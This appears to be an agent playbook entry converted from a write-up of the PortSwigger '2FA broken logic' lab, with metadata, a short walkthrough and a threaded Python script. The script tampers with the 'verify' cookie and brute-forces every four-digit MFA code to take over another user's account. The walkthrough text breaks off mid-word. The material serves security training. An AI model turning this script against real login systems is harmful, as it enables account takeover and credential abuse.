---
id: challenge-2fa-broken-logic-0d101a
name: 2FA broken logic
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: 2FA broken logic! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [2fa broken logic, general, unknown, broken, logic]
tools: [burpsuite, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-1a5645217ba2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# 2FA broken logic

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-1a5645217ba2.json` (`TECH-2E24636B87906177`)
**Source validation:** `imported`

## When to use

- 2FA broken logic
- general
- Unknown

## Steps

### 1. Exploitation

Login page: Let's try to login as user wiener, and intercept all requests via Burp Suite: When we clicked the Log in button, it'll send a POST request to /login, with parameter username and password. After the POST request is sent, the application will set a new cookie for us: verify=. Hmm... What if I change the verify cookie to another users? Like carlos. Let's go to the Email client to get the security code: Security code: 0267 Then send the security code and intercept the request via Burp Su

```python
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def sendRequest(url, cookie, number):
    loginData = {
        'mfa-code': number
    }

    # Display current number and use \r to clear previous line
    print(f'[*] Trying number: {number}', end='\r')

    loginRequestText = requests.post(url, cookies=cookie, data=loginData).text

    if 'Incorrect security code' not in loginRequestText:
        print(f'[+] Found security code: {number}')

def main():
    url = 'https://0ab100fb0332774dc02726db00f20057.web-security-academy.net/login2'
    cookie = {
        'session': '2cK9ym9I9zf0e0p9IECgOqDGUoJfnYT4',
        'verify': 'carlos'
    }

    # Generate number 0000 to 9999 into a list
    listNumbers = [f'{i:04d}' for i in range(10000)]
    
    for number in listNumbers:
        thread = Thread(target=sendRequest, args=(url, cookie, number))
        thread.start()

        # You can adjust how fast of each connection. 0.05s is recommended.
        sleep(0.05)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# python3 enum_2fa_code.py [+] Found security code: 1814

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
